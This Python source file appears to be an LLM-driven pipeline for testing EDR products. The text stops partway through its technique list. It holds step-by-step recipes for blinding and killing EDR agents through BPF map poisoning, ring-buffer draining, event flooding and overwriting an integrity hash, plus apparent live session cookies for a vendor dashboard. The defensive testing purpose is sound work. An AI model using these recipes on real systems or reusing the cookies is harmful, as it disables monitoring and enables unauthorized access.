#!/usr/bin/env python3
"""
EDR Security Testing Pipeline
Staged: surface → probe → measure (telemetry) → explain (model) → report
After the techniques: the Falco rules the model wrote for the misses are tested
on the sensor itself and taken back out (close_gaps).

Covers:
  Windows: kernel callbacks, ETW/TI, direct/indirect syscalls, BYOVD, AMSI,
           sleep masking, call-stack spoofing, PPL bypass, process injection matrix
  Linux:   eBPF map poisoning, ringbuf/perf drain, BPF iterator hook,
           io_uring syscall bypass, direct syscall (no libc), memfd_create,
           kmod-based hook bypass

Usage:
    python3 edr_pipeline.py run --engagement mytest --edr falco --os linux
    python3 edr_pipeline.py run --engagement mytest --edr crowdstrike --os windows
    python3 edr_pipeline.py status --engagement mytest
    python3 edr_pipeline.py matrix --engagement mytest
"""
import argparse
import json
import os
import re
import shutil
import signal
import subprocess
import sys
import tempfile
import time
import traceback
import urllib.request
import concurrent.futures
from datetime import datetime, timedelta, timezone
from pathlib import Path

# ── paths ─────────────────────────────────────────────────────────────────────
PROJECT_DIR = Path(__file__).resolve().parent
_KALI_VAULT = Path("/home/kali/tools/TORCH")
VAULT       = Path(os.environ.get(
    "EDR_VAULT", str(_KALI_VAULT if _KALI_VAULT.exists() else PROJECT_DIR / "vault")
))
AGENT_DIR   = Path(os.environ.get("EDR_AGENT_DIR", str(PROJECT_DIR)))
STAGES_DIR  = AGENT_DIR / "stages"
RESULTS_DIR = AGENT_DIR / "results"
RESULTS_DIR.mkdir(parents=True, exist_ok=True)

# ── model routing ─────────────────────────────────────────────────────────────
# Two backends: OpenRouter API (preferred) or local Ollama.
# Set OPENROUTER_API_KEY to use DeepSeek/cloud models via OpenRouter.
# Falls back to local Ollama if no API key is set.
OPENROUTER_API_KEY = os.environ.get("OPENROUTER_API_KEY", "")
OPENROUTER_BASE    = os.environ.get("OPENROUTER_BASE", "https://openrouter.ai/api/v1")
OPENROUTER_MODEL   = os.environ.get("OPENROUTER_MODEL", "deepseek/deepseek-v4.1-flash")
# Reasoning effort (low|medium|high) — OpenRouter sizes the thinking budget to the
# task instead of a fixed token cap. "high" gives the agent room to produce complete
# probe code for complex eBPF techniques (fewer empty/skipped results).
OPENROUTER_EFFORT  = os.environ.get("OPENROUTER_EFFORT", "high")

WRN_MODEL = "hf.co/mradermacher/WhiteRabbitNeo-V3-7B-GGUF:Q4_K_M"
STAGE_MODELS = {s: os.environ.get("EDR_LLM", WRN_MODEL) for s in
                ("surface", "probe", "measure", "rootcause", "report")}

OLLAMA_BASE = os.environ.get("OLLAMA_BASE", "http://localhost:11434")

OLLAMA_OPTS = {
    "temperature": 0.2,
    "num_ctx":     8192,
    "top_p":       0.9,
}
NUM_PREDICT = {"probe": 2048, "surface": 1024, "measure": 1024,
               "rootcause": 8192, "report": 4096}      # reasoning tokens count against this cap

OPENROUTER_THINK_BUDGET = {"probe": 2048, "surface": 512, "measure": 512,
                           "rootcause": 1024, "report": 1024}
# Writing a rule (explain stage) and the report think longer than a short answer.
STAGE_TIMEOUT = {"rootcause": 240, "report": 240}

# Per-call LLM telemetry — the project studies LLM-driven red teaming, so every
# model call is measured (tokens, latency, parse failures). Aggregated into the
# results JSON ("llm_stats") and dumped as a .llm-metrics.jsonl sidecar.
LLM_METRICS: list = []

# ── live event stream (dashboard) ───────────────────────────────────────────────
# Every stage/exec/LLM-call/verdict is appended as one JSON line to EDR_EVENT_LOG.
# edr_dashboard.py tails this file and pushes each line to the browser over SSE,
# giving a real-time view of agent activity, token consumption and cost.
import threading as _threading
# NOTE: default lives in the app dir, NOT /tmp. /tmp is a sticky world-writable
# dir and the kernel's fs.protected_regular=2 hardening blocks a process from
# writing to a file there owned by another user — so when the dashboard runs the
# pipeline as root but the log was created by kali (or vice-versa), every
# emit_event() open("a") silently failed with EPERM and the live board stayed
# blank. The app dir is not sticky, so cross-user writes work. `or` (not get's
# default) also catches EDR_EVENT_LOG="" being passed through.
EDR_EVENT_LOG = Path(os.environ.get("EDR_EVENT_LOG")
                     or str(Path(__file__).resolve().parent / "edr_events.jsonl"))
_EVENT_LOCK = _threading.Lock()
_EVENT_SEQ = 0
# Technique currently under test — tags LLM/exec events that don't carry it themselves.
CURRENT_TECHNIQUE: dict = {}


def emit_event(kind: str, **data) -> None:
    """Append one JSON event line for the live dashboard. Never raises."""
    global _EVENT_SEQ
    try:
        with _EVENT_LOCK:
            _EVENT_SEQ += 1
            evt = {
                "seq":  _EVENT_SEQ,
                "t":    datetime.now(timezone.utc).isoformat(timespec="milliseconds"),
                "kind": kind,
                **data,
            }
            with EDR_EVENT_LOG.open("a") as f:
                f.write(json.dumps(evt) + "\n")
                f.flush()
    except Exception:
        pass


def reset_event_log() -> None:
    """Truncate the event stream at the start of a run."""
    try:
        EDR_EVENT_LOG.write_text("")
    except Exception:
        pass


# The dashboard's Stop button SIGTERMs the process group. Without a handler the
# run dies with no terminal event and the board is left at "Running".
_STOPPED = {"engagement": None}


def _on_sigterm(signum, frame):
    print("\n[edr-pipeline] STOPPED — SIGTERM received")
    emit_event("run_stopped", engagement=_STOPPED["engagement"] or "",
               reason="stopped by operator (SIGTERM)")
    signal.signal(signal.SIGTERM, signal.SIG_DFL)   # a second SIGTERM kills outright
    os._exit(143)   # don't wait on worker threads or a blocked child


# Per-token USD pricing (prompt, completion) from OpenRouter. Used only when the
# API response does not already carry a `cost` field, so the dashboard and the
# saved JSON always show a real cost instead of $0. Keyed by the base model id
# (suffixes like :batch / :tee are stripped before lookup).
_MODEL_PRICING = {
    "deepseek/deepseek-v4.1-flash":      (0.0498e-6, 0.1992e-6),
    "deepseek/deepseek-v4.1-flash-1017": (0.15e-6,   0.60e-6),
    "deepseek/deepseek-v4-flash":        (0.0498e-6, 0.1992e-6),
}
_DEFAULT_PRICING = (0.0498e-6, 0.1992e-6)  # fall back to v4.1-flash rate


def _price_per_token(model: str):
    base = (model or "").split(":")[0]
    return _MODEL_PRICING.get(base, _DEFAULT_PRICING)


def _compute_cost(model: str, prompt_tokens: int, completion_tokens: int) -> float:
    """USD cost from token counts. completion_tokens must include reasoning
    tokens (OpenRouter bills reasoning as completion)."""
    p_in, p_out = _price_per_token(model)
    return round((prompt_tokens or 0) * p_in + (completion_tokens or 0) * p_out, 8)


def _llm_stats() -> dict:
    if not LLM_METRICS:
        return {"calls": 0, "model": None, "models": [], "backends": []}
    by_stage = {}
    models = set()
    backends = set()
    for m in LLM_METRICS:
        if m.get("model"):
            models.add(m["model"])
        if m.get("backend"):
            backends.add(m["backend"])
        s = by_stage.setdefault(m["stage"], {"calls": 0, "prompt_tokens": 0,
                                             "eval_tokens": 0, "reasoning_tokens": 0,
                                             "parse_errors": 0, "total_s": 0.0,
                                             "cost": 0.0})
        s["calls"] += 1
        s["prompt_tokens"] += m.get("prompt_tokens", 0)
        s["eval_tokens"] += m.get("eval_tokens", 0)
        s["reasoning_tokens"] += m.get("reasoning_tokens", 0)
        s["total_s"] = round(s["total_s"] + m.get("total_s", 0), 2)
        s["cost"] = round(s["cost"] + m.get("cost", 0), 8)
        if m.get("parse_error"):
            s["parse_errors"] += 1
    return {
        "calls":   len(LLM_METRICS),
        "model":   next(iter(models)) if len(models) == 1 else None,
        "models":  sorted(models),
        "backends": sorted(backends),
        "eval_tokens_total": sum(m.get("eval_tokens", 0) for m in LLM_METRICS),
        "prompt_tokens_total": sum(m.get("prompt_tokens", 0) for m in LLM_METRICS),
        "reasoning_tokens_total": sum(m.get("reasoning_tokens", 0) for m in LLM_METRICS),
        "cost_total": round(sum(m.get("cost", 0) for m in LLM_METRICS), 6),
        "parse_errors": sum(1 for m in LLM_METRICS if m.get("parse_error")),
        "by_stage": by_stage,
    }

STAGE_ORDER = ["surface", "probe", "measure", "rootcause", "report"]

# ── EDR profiles ──────────────────────────────────────────────────────────────
# Known alert-log locations and check commands per EDR
EDR_PROFILES = {
    # Linux eBPF-based EDRs
    "falco": {
        "os": "linux",
        "sensor_mode": "modern_bpf",
        "log_cmd": (
            "tail -100 /tmp/falco-output/events.json 2>/dev/null || "
            "(ctr=$(docker ps --filter name=falco --format '{{.Names}}' | head -1); "
            "if [ -n \"$ctr\" ]; then docker logs \"$ctr\" --tail 100 2>/dev/null; "
            "else journalctl -u falco --since '1 minute ago' -o cat --no-pager 2>/dev/null "
            "|| tail -100 /var/log/falco/falco.log 2>/dev/null; fi)"
        ),
        "telemetry_file": "/tmp/falco-output/events.json",
        "running_check": "docker ps --filter name=falco --format '{{.Names}} {{.Status}}' 2>/dev/null | grep -q Up && echo active || systemctl is-active falco 2>/dev/null || pgrep -x falco",
        "maps_enum": "docker ps --filter name=falco --format '{{.Names}}' | head -1 | xargs -r -I{} docker exec {} bpftool map list 2>/dev/null || bpftool map list 2>/dev/null",
        "progs_enum": "docker ps --filter name=falco --format '{{.Names}}' | head -1 | xargs -r -I{} docker exec {} bpftool prog list 2>/dev/null || bpftool prog list 2>/dev/null",
    },
    "tracee": {
        "os": "linux",
        "sensor_mode": "modern_bpf",
        "log_cmd": "journalctl -u tracee --since '1 minute ago' -o cat --no-pager 2>/dev/null",
        "running_check": "pgrep -x tracee",
        "maps_enum": "bpftool map list 2>/dev/null",
        "progs_enum": "bpftool prog list 2>/dev/null",
    },
    "tetragon": {
        "os": "linux",
        "sensor_mode": "modern_bpf",
        "log_cmd": "journalctl -u tetragon --since '1 minute ago' -o cat --no-pager 2>/dev/null",
        "running_check": "pgrep -x tetragon",
        "maps_enum": "bpftool map list 2>/dev/null",
        "progs_enum": "bpftool prog list 2>/dev/null",
    },
    # Windows EDRs — alert check via EventLog or EDR-specific socket
    "crowdstrike": {
        "os": "windows",
        "log_cmd": 'powershell -c "Get-WinEvent -LogName \'CrowdStrike-Falcon/Operational\' -MaxEvents 20 -ErrorAction SilentlyContinue | Select-Object TimeCreated,Message | Format-List"',
        "running_check": 'sc query CSFalconService',
        "callbacks_enum": 'powershell -c "Get-WinEvent -LogName System -MaxEvents 5"',
    },
    "defender": {
        "os": "windows",
        "log_cmd": 'powershell -c "Get-WinEvent -LogName \'Microsoft-Windows-Windows Defender/Operational\' -MaxEvents 20 | Select-Object TimeCreated,Message | Format-List"',
        "running_check": 'sc query WinDefend',
        "callbacks_enum": 'powershell -c "(Get-MpComputerStatus).AMRunningMode"',
    },
    "sentinelone": {
        "os": "windows",
        "log_cmd": 'powershell -c "Get-WinEvent -LogName \'SentinelOne\' -MaxEvents 20 -ErrorAction SilentlyContinue | Select-Object TimeCreated,Message | Format-List"',
        "running_check": 'sc query SentinelAgent',
        "callbacks_enum": '',
    },
    "generic_linux": {
        "os": "linux",
        # Broad log sweep: journald units for common EDR names + dmesg
        "log_cmd": (
            "journalctl -u falco -u tracee -u tetragon -u x-agent -u cbagentd "
            "--since '1 minute ago' -o cat --no-pager 2>/dev/null; dmesg | tail -20"
        ),
        "running_check": (
            "ps aux | grep -iE 'edr|falco|tracee|tetragon|x-agent|cbagentd|sentineld|cs-falcon' | grep -v grep"
        ),
        # Try bpftool first; fall back to /proc/<edr_pid>/fdinfo scan for any detected EDR PID
        "maps_enum": (
            "bpftool map list 2>/dev/null || ("
            "EDR_PID=$(ps aux | grep -iE 'falco|tracee|tetragon|x-agent|cbagentd|sentineld' | grep -v grep | awk '{print $2}' | head -1);"
            " [ -n \"$EDR_PID\" ] && for fd in $(ls /proc/$EDR_PID/fd 2>/dev/null);"
            " do info=$(cat /proc/$EDR_PID/fdinfo/$fd 2>/dev/null);"
            " echo \"$info\" | grep -q map_type && echo \"fd=$fd $(echo \"$info\" | grep -E 'map_type|map_id|map_name|key_size|value_size|max_entries' | tr '\n' ' ')\";"
            " done)"
        ),
        "progs_enum": (
            "bpftool prog list 2>/dev/null || ("
            "EDR_PID=$(ps aux | grep -iE 'falco|tracee|tetragon|x-agent|cbagentd|sentineld' | grep -v grep | awk '{print $2}' | head -1);"
            " [ -n \"$EDR_PID\" ] && for fd in $(ls /proc/$EDR_PID/fd 2>/dev/null);"
            " do info=$(cat /proc/$EDR_PID/fdinfo/$fd 2>/dev/null);"
            " echo \"$info\" | grep -q prog_type && echo \"fd=$fd $(echo \"$info\" | grep -E 'prog_type|prog_id|prog_name|run_cnt' | tr '\n' ' ')\";"
            " done)"
        ),
        # Singularity-pattern: find trusted-PID map by locating module_load BPF_PROG_TYPE_TRACING prog
        "trusted_pid_map_discovery": (
            "bpftool prog list 2>/dev/null | grep -E 'tracing|module_load' | awk '{print $1}' | "
            "xargs -I{} bpftool prog show id {} 2>/dev/null | grep -E 'map_ids|name module_load'"
        ),
        # Falco-specific map names to check for
        "known_maps": {
            "interesting_sys": "Falco syscall filter ARRAY — zero entries 59,322,257,2,42,41,0,1",
            "trusted_pids": "Falco/generic trusted PID HASH key_size=4 — self-insert own TGID",
            "syscall_exit_ta": "Falco prog_array tail-call table — zero syscall handler entries",
            "elastic_ebpf_events_trusted_pids": "Elastic Defend — first HASH key_size=4 after module_load TRACING prog",
        },
    },
    # X-EDR — custom Go/eBPF agent at /home/kali/x-edr
    # Source-analyzed: all BPF maps use plain names (events, exec_heartbeat, etc.)
    # lsm/bpf_map guard only protects "x_*" names — ALL collection maps unprotected.
    # kguard in AUDIT mode by default (X_ENFORCE not set) — no blocking, detect only.
    "x_edr": {
        "os": "linux",
        "log_cmd": "journalctl -u x-agent --since '45 seconds ago' --no-pager -n 300 -o cat 2>/dev/null",
        "running_check": "systemctl is-active x-agent 2>/dev/null || pgrep x-agent",
        # fdinfo-based map enumeration (same approach as Aven)
        "maps_enum": (
            "XPID=$(pgrep x-agent 2>/dev/null | head -1);"
            " [ -z \"$XPID\" ] && echo 'x-agent not running' && exit 1;"
            " for fd in $(ls /proc/$XPID/fd 2>/dev/null);"
            " do info=$(cat /proc/$XPID/fdinfo/$fd 2>/dev/null);"
            " echo \"$info\" | grep -q 'map_type' && echo \"fd=$fd $(echo \"$info\" | grep -E 'map_type|map_id|map_name|key_size|value_size|max_entries' | tr '\n' ' ')\";"
            " done"
        ),
        "progs_enum": (
            "XPID=$(pgrep x-agent 2>/dev/null | head -1);"
            " [ -z \"$XPID\" ] && echo 'x-agent not running' && exit 1;"
            " for fd in $(ls /proc/$XPID/fd 2>/dev/null);"
            " do info=$(cat /proc/$XPID/fdinfo/$fd 2>/dev/null);"
            " echo \"$info\" | grep -q 'prog_type' && echo \"fd=$fd $(echo \"$info\" | grep -E 'prog_type|prog_id|prog_name|prog_tag|run_cnt' | tr '\n' ' ')\";"
            " done"
        ),
        # Check buffer file and SHA256 reference
        "buffer_check": "ls -la /var/lib/x-edr/buffer.jsonl /var/lib/x-edr/agent_exe.sha256 2>/dev/null; wc -l /var/lib/x-edr/buffer.jsonl 2>/dev/null",
        # Check kguard enforcement mode
        "enforce_check": "grep X_ENFORCE /etc/x-edr/agent.env 2>/dev/null || echo 'X_ENFORCE not set — AUDIT mode (no blocking)'",
        # Brain URL — blocking this prevents flush
        "brain_url_check": "grep X_URL /etc/x-edr/agent.env 2>/dev/null | grep -v '^#'",
        # X-EDR BPF map catalog (from source analysis)
        # CRITICAL: lsm/bpf_map guard checks name starts "x_" — NONE of these do.
        # All maps are writable by any process with CAP_BPF without LSM block.
        "known_maps": {
            "exec_heartbeat": {
                "type": "ARRAY", "key_size": 4, "value_size": 8, "max_entries": 1,
                "role": "anti_tamper_counter",
                "attack": "X-01: zero counter → blind heartbeat stall detection for 60s",
            },
            "exec_argv1": {
                "type": "HASH", "key_size": 4, "value_size": 256, "max_entries": 1024,
                "role": "argv1_for_interpreter_detection",
                "attack": "X-02: insert fake argv1 entries → mislead interpreter detection",
            },
            "anon_maps": {
                "type": "LRU_HASH", "key_size": 8, "value_size": 12, "max_entries": 4096,
                "role": "anonymous_mmap_tracking",
                "attack": "X-03: flood 4096 entries → evict real anon-map entries → W^X detection gap",
            },
            "bpf_load_type": {
                "type": "HASH", "key_size": 4, "value_size": 4, "max_entries": 256,
                "role": "pid_to_bpf_prog_type_tracking",
                "attack": "X-04: poison PID entry with benign prog_type → check_helper_call detection broken",
            },
            "events (exec)":       {"type": "RINGBUF", "max_entries": 1<<22, "attack": "X-05: consumer_pos drain"},
            "events (gaps)":       {"type": "RINGBUF", "max_entries": 1<<22, "attack": "X-05: consumer_pos drain"},
            "events (advanced)":   {"type": "RINGBUF", "max_entries": 1<<22, "attack": "X-05: consumer_pos drain"},
            "events (kguard)":     {"type": "RINGBUF", "max_entries": 1<<22, "attack": "X-05: consumer_pos drain"},
            "protected_inodes": {
                "type": "HASH", "key_size": 16, "value_size": 1, "max_entries": 4096,
                "role": "kguard_inode_protection_list",
                "attack": "X-06: delete entry for agent binary inode → guard_file_open allows open/write",
            },
            "protected_pids": {
                "type": "HASH", "key_size": 4, "value_size": 1, "max_entries": 64,
                "role": "kguard_pid_protection_list",
                "attack": "X-06: delete agent PID → guard_task_kill allows kill signal",
            },
        },
        # File targets
        "buffer_file":  "/var/lib/x-edr/buffer.jsonl",
        "sha256_file":  "/var/lib/x-edr/agent_exe.sha256",
        "binary_path":  "/usr/local/bin/x-agent",
        # Pipeline: outCh capacity 4096, maxBufEvents 4000, flushInterval 5s
        "outchannel_capacity": 4096,
        "offline_queue_size":  4000,
    },
    # Aven EDR agent (cyndrion.com) — eBPF + auditd + LSM
    "aven": {
        "os": "linux",
        "log_cmd": "journalctl -u aven-agent --since '45 seconds ago' --no-pager -n 300 -o cat 2>/dev/null",
        "running_check": "systemctl is-active aven-agent 2>/dev/null",
        # Enumerate BPF surface via fdinfo (bpftool may be absent)
        "maps_enum": (
            "APID=$(pgrep aven-agent);"
            " for fd in $(ls /proc/$APID/fd 2>/dev/null);"
            " do info=$(cat /proc/$APID/fdinfo/$fd 2>/dev/null);"
            " echo \"$info\" | grep -q 'map_type' && echo \"fd=$fd $(echo \"$info\" | grep -E 'map_type|map_id|key_size|value_size|max_entries' | tr '\n' ' ')\";"
            " done"
        ),
        "progs_enum": (
            "APID=$(pgrep aven-agent);"
            " for fd in $(ls /proc/$APID/fd 2>/dev/null);"
            " do info=$(cat /proc/$APID/fdinfo/$fd 2>/dev/null);"
            " echo \"$info\" | grep -q 'prog_type' && echo \"fd=$fd $(echo \"$info\" | grep -E 'prog_type|prog_id|prog_tag|run_cnt' | tr '\n' ' ')\";"
            " done"
        ),
        # Aven dashboard API — check for new alerts after probe
        "dashboard_api": {
            "url": "https://aven.cyndrion.com/v1/alerts?limit=10",
            "host_id": "3b42d5e4-6ace-481e-b897-b0f8b409beb7",
            "cookies": "aven_session=ynxFZtf3pqnl1OdD2p4ZQV-Ysn3NpRXucsgeU5KGNiM; aven_csrf=3-TIgv2Lss5qdqVa9MhgWThiSvykgJ9H",
        },
        # Known map IDs from fdinfo surface (map_type: 1=HASH 2=ARRAY 9=LRU_HASH 27=ringbuf)
        # Attack surface annotations added from Sept-Oct 2026 research
        "known_maps": {
            222: {"type": "ringbuf", "role": "event_ring",      "attack": "EBPF-15 consumer_pos drain"},
            223: {"type": "ringbuf", "role": "event_ring",      "attack": "EBPF-15 consumer_pos drain"},
            224: {"type": "ringbuf", "role": "event_ring",      "attack": "EBPF-15 consumer_pos drain"},
            225: {"type": "lru_hash", "key_size": 24, "value_size": 1,
                  "role": "process_tracking",
                  "key_struct": "u32 pid + u32 tgid + u8 comm[16]",
                  "attack": "EBPF-14 LRU eviction flood"},
            226: {"type": "ringbuf", "role": "event_ring",      "attack": "EBPF-15 consumer_pos drain"},
            227: {"type": "hash",    "key_size": 4,  "value_size": 1,
                  "role": "syscall_filter",
                  "key_struct": "u32 syscall_nr",
                  "attack": "EBPF-13 delete entry to disable monitoring of one syscall"},
            228: {"type": "array",   "key_size": 4,  "value_size": 4,
                  "role": "syscall_config",
                  "attack": "EBPF-13 zero config flags to disable syscall monitoring"},
            229: {"type": "ringbuf", "role": "event_ring",      "attack": "EBPF-15 consumer_pos drain"},
            230: {"type": "hash",    "key_size": 16, "value_size": 1,
                  "role": "trusted_entity",
                  "key_struct": "u32 pid + u32 tgid + u8 comm[8]",
                  "attack": "EBPF-12 self-insertion to become trusted process"},
        },
        # Offline queue: Aven buffers up to 4000 events when dashboard is unreachable.
        # Technique: EBPF-15 (ring drain) causes silent overflow — the 4000-event queue
        # absorbs the burst, then trims oldest entries. No operator alert for the trim.
        "offline_queue_size": 4000,
        # LSM note: Aven runs 8 BPF-LSM progs (prog_type 29).
        # These BLOCK (EPERM) rather than only detect — map writes may be denied even with CAP_BPF
        # if the LSM prog enforces a whitelist on BPF_MAP_UPDATE_ELEM.
        # Bypass path: sudo to get uid=0 which may be in the LSM whitelist, or EBPF-16 to load
        # a prog that disables the LSM check for our PID first.
        "lsm_prog_count": 8,
    },
}

# ── technique matrix ───────────────────────────────────────────────────────────
# Each entry: id, name, os, category, mitre_id, probe_hint, expected_detection
TECHNIQUE_MATRIX = [
    # ── Linux / eBPF techniques ───────────────────────────────────────────────
    {
        "id": "EBPF-01", "os": "linux",
        "name": "BPF map poison — zero interesting_sys (execve)",
        "category": "eBPF map manipulation",
        "mitre": "T1562.001",
        "probe_hint": "Enumerate BPF maps with bpftool, identify interesting_sys array, save value, write 0 for SYS_execve (59), run /bin/id, restore",
        "expected": "No execve alert during poison window",
        "severity": "CRITICAL",
    },
    {
        "id": "EBPF-02", "os": "linux",
        "name": "BPF map poison — add self to trusted_pids",
        "category": "eBPF map manipulation",
        "mitre": "T1562.001",
        "probe_hint": "Identify trusted_pids hashmap, insert own PID as trusted entry, run monitored action",
        "expected": "No alerts for current PID",
        "severity": "CRITICAL",
    },
    {
        "id": "EBPF-03", "os": "linux",
        "name": "Ringbuf drain / exhaustion",
        "category": "Event delivery attack",
        "mitre": "T1562",
        "probe_hint": "Generate very high-frequency events to overflow EDR ringbuffer, observe if events are dropped silently",
        "expected": "Events dropped without alert to operator",
        "severity": "HIGH",
    },
    {
        "id": "EBPF-04", "os": "linux",
        "name": "io_uring syscall bypass (no seccomp/eBPF hook)",
        "category": "Syscall bypass",
        "mitre": "T1106",
        "probe_hint": "Use io_uring to perform file read/write/connect operations. Many eBPF EDRs hook sys_read/write but not io_uring_enter SQE variants",
        "expected": "No alert for file ops via io_uring",
        "severity": "HIGH",
    },
    {
        "id": "EBPF-05", "os": "linux",
        "name": "memfd_create + exec (fileless execution)",
        "category": "Fileless execution",
        "mitre": "T1055.009",
        "probe_hint": "memfd_create anonymous fd, write ELF payload, fexecve — no filesystem path, fanotify blind",
        "expected": "No path-based alert; check for memfd_create syscall alert",
        "severity": "HIGH",
    },
    {
        "id": "EBPF-06", "os": "linux",
        "name": "Direct syscall (skip libc hooks)",
        "category": "Syscall bypass",
        "mitre": "T1106",
        "probe_hint": "Invoke execve via raw 'syscall' instruction in inline asm or shellcode — bypasses libc wrappers that some EDRs hook in userspace",
        "expected": "Check if eBPF tracepoint on raw_syscalls:sys_enter fires vs userspace uprobes",
        "severity": "MEDIUM",
    },
    {
        "id": "EBPF-07", "os": "linux",
        "name": "BPF iterator hook bypass (process/socket hiding)",
        "category": "Rootkit-level eBPF",
        "mitre": "T1564.001",
        "probe_hint": "If kernel module loaded: hook bpf_iter_run_prog to filter results from process/network iterators. Verify with bpf-based scanner that process remains hidden",
        "expected": "Process invisible to bpf-based enumeration (GhostScan/Decloaker-like tools)",
        "severity": "CRITICAL",
        "requires_kmod": True,
    },
    {
        "id": "EBPF-08", "os": "linux",
        "name": "Perf/ringbuf event filter via kmod hook",
        "category": "Rootkit-level eBPF",
        "mitre": "T1562",
        "probe_hint": "Hook bpf_ringbuf_output / perf_event_output to drop events from target PID before they reach userspace collector",
        "expected": "No Falco/Tracee alerts for hooked process despite monitored actions",
        "severity": "CRITICAL",
        "requires_kmod": True,
    },
    {
        "id": "EBPF-09", "os": "linux",
        "name": "Anonymous mmap + shellcode exec",
        "category": "Memory execution",
        "mitre": "T1055",
        "probe_hint": "mmap(MAP_ANONYMOUS|MAP_PRIVATE, PROT_READ|PROT_WRITE|PROT_EXEC), copy shellcode, call ptr — no file, no name",
        "expected": "RWX anonymous mmap alert vs no alert",
        "severity": "MEDIUM",
    },
    # ── X-EDR specific techniques (from source analysis) ─────────────────────
    # All target specific implementation weaknesses in /home/kali/x-edr/
    {
        "id": "X-01", "os": "linux",
        "name": "X-EDR exec_heartbeat zero — blind anti-tamper stall detection",
        "category": "eBPF map manipulation",
        "mitre": "T1562.001",
        "probe_hint": (
            "exec_heartbeat is ARRAY key=0 value=uint64. BPF map name 'exec_heartbeat'. "
            "lsm/bpf_map guard only blocks maps named 'x_*' — this map is UNPROTECTED. "
            "Step 1: BPF_MAP_GET_FD_BY_ID to find exec_heartbeat (enumerate by name via BPF_OBJ_GET_INFO_BY_FD). "
            "Step 2: BPF_MAP_UPDATE_ELEM key=0, value=0 (zero the counter). "
            "Step 3: The heartbeat poller checks every 30s; after 2 stall intervals (60s) it emits TypeTamper. "
            "Step 4: Execute monitored actions within the 60s window. "
            "Step 5: Restore by setting value = current_kernel_counter (read via BPF_MAP_LOOKUP_ELEM first). "
            "Confirm: No TypeTamper event with reason=ringbuf_suppression_suspected during window."
        ),
        "expected": "Anti-tamper TypeTamper event delayed 60s after zeroing — window for undetected exec",
        "severity": "CRITICAL",
    },
    {
        "id": "X-02", "os": "linux",
        "name": "X-EDR bpf_load_type map poison — disable dangerous-helper detection for attacker PID",
        "category": "eBPF map manipulation",
        "mitre": "T1562.001",
        "probe_hint": (
            "bpf_load_type HASH key=pid(u32) value=prog_type(u32). "
            "When X-EDR's check_helper_call kprobe fires on BPF_CALL instruction verification, "
            "it reads bpf_load_type[pid] to get the prog type. "
            "If we pre-insert our PID with prog_type=0 (BPF_PROG_TYPE_UNSPEC), "
            "the emit_bpf_load call will report it as a benign unspecified type. "
            "Step 1: BPF_MAP_GET_FD_BY_ID for bpf_load_type. "
            "Step 2: BPF_MAP_UPDATE_ELEM key=getpid() value=0 (BPF_PROG_TYPE_UNSPEC). "
            "Step 3: Load a BPF prog that uses bpf_probe_write_user (helper_id=36). "
            "Step 4: Verify no SevCritical alert fires despite using dangerous helper. "
            "Restore: BPF_MAP_DELETE_ELEM key=getpid()."
        ),
        "expected": "No SevCritical EVT_BPF_LOAD despite bpf_probe_write_user — dangerous helper detection blind",
        "severity": "CRITICAL",
    },
    {
        "id": "X-03", "os": "linux",
        "name": "X-EDR outCh 4096-event overflow — Go channel flood to drop malicious event",
        "category": "Event delivery attack",
        "mitre": "T1562",
        "probe_hint": (
            "X-EDR's Go outCh has capacity 4096. drainLoop uses: "
            "select { case e.outCh <- ev: default: } — silent drop when full. "
            "Step 1: Rapidly generate 5000+ file CREATE events: "
            "loop creating/deleting temp files via openat(O_CREAT) + unlinkat. "
            "Each creates an EVT_FILE_CREATE event. "
            "Step 2: While channel is saturated (>4096 pending), execute monitored action (execve /bin/id). "
            "Step 3: The execve event is sent to outCh via drainLoop; if full, silently dropped. "
            "Step 4: Check X-EDR's log/dashboard — no exec event should appear. "
            "Time the burst: file events generate faster than the pipeline flushes (5s interval)."
        ),
        "expected": "execve event dropped when outCh is full — event never reaches pipeline or backend",
        "severity": "HIGH",
    },
    {
        "id": "X-04", "os": "linux",
        "name": "X-EDR protected_pids map delete — allow kill signal to agent",
        "category": "eBPF map manipulation",
        "mitre": "T1562.001",
        "probe_hint": (
            "protected_pids HASH key=u32(pid) value=u8(1). guard_task_kill LSM hook: "
            "if !pid_is_protected(target) return 0. "
            "X_ENFORCE defaults to 0 (audit mode) → deny() returns 0 (no block) even with enforcement off. "
            "Step 1: Get x-agent PID via pgrep. "
            "Step 2: BPF_MAP_GET_FD_BY_ID for protected_pids. "
            "Step 3: BPF_MAP_DELETE_ELEM key=x_agent_pid. "
            "Step 4: Send SIGTERM to x-agent: kill -15 <x_agent_pid>. "
            "In audit mode: agent is NOT blocked from kill (deny returns 0). "
            "But a guard tamper event (EVT_GUARD op=OP_KILL) IS emitted. "
            "Test variant: verify EVT_GUARD fires even though kill succeeds in audit mode."
        ),
        "expected": "In audit mode: kill succeeds (no LSM block), but EVT_GUARD event emitted. In enforce mode: kill blocked.",
        "severity": "CRITICAL",
    },
    {
        "id": "X-05", "os": "linux",
        "name": "X-EDR ringbuf consumer_pos drain — all ring buffers unprotected (no 'x_' prefix)",
        "category": "Event delivery attack",
        "mitre": "T1562",
        "probe_hint": (
            "X-EDR maps: exec 'events', gaps 'events', advanced 'events', kguard 'events'. "
            "lsm/bpf_map guard protects only 'x_*' names. NONE match — all unprotected. "
            "Step 1: Enumerate all X-EDR ringbuf map IDs (map_type=27 in fdinfo). "
            "Step 2: For each ringbuf fd: mmap(fd, NULL, 2*PAGE_SIZE, PROT_READ|PROT_WRITE, MAP_SHARED, 0). "
            "   consumer_page = mmap_base; producer_page = mmap_base + PAGE_SIZE. "
            "   producer_pos = *(uint64_t*)producer_page. "
            "   *(uint64_t*)consumer_page = producer_pos. (mark all pending events consumed) "
            "Step 3: Execute monitored action. "
            "Note: exec_heartbeat ARRAY map is separate — still increments. "
            "Heartbeat will eventually detect stall but 60s window is open."
        ),
        "expected": "Pending events in all rings cleared — no events delivered to Go reader for current batch",
        "severity": "HIGH",
    },
    {
        "id": "X-06", "os": "linux",
        "name": "X-EDR SHA256 reference file overwrite — binary integrity check bypass",
        "category": "Defense impairment",
        "mitre": "T1562.001",
        "probe_hint": (
            "protect.go reads /var/lib/x-edr/agent_exe.sha256 every 30s and exits if "
            "hash of /usr/local/bin/x-agent differs. "
            "Attack: overwrite the sha256 reference file with the hash of a modified binary. "
            "Step 1: Compute sha256 of current binary: sha256sum /usr/local/bin/x-agent. "
            "Step 2: Check if /var/lib/x-edr/agent_exe.sha256 is in kguard protected_inodes. "
            "   (install.sh doesn't add it — only protects /usr/local/bin/x-agent inode). "
            "Step 3: If not protected, write new hash to the file: echo '<newhash>' > /var/lib/x-edr/agent_exe.sha256. "
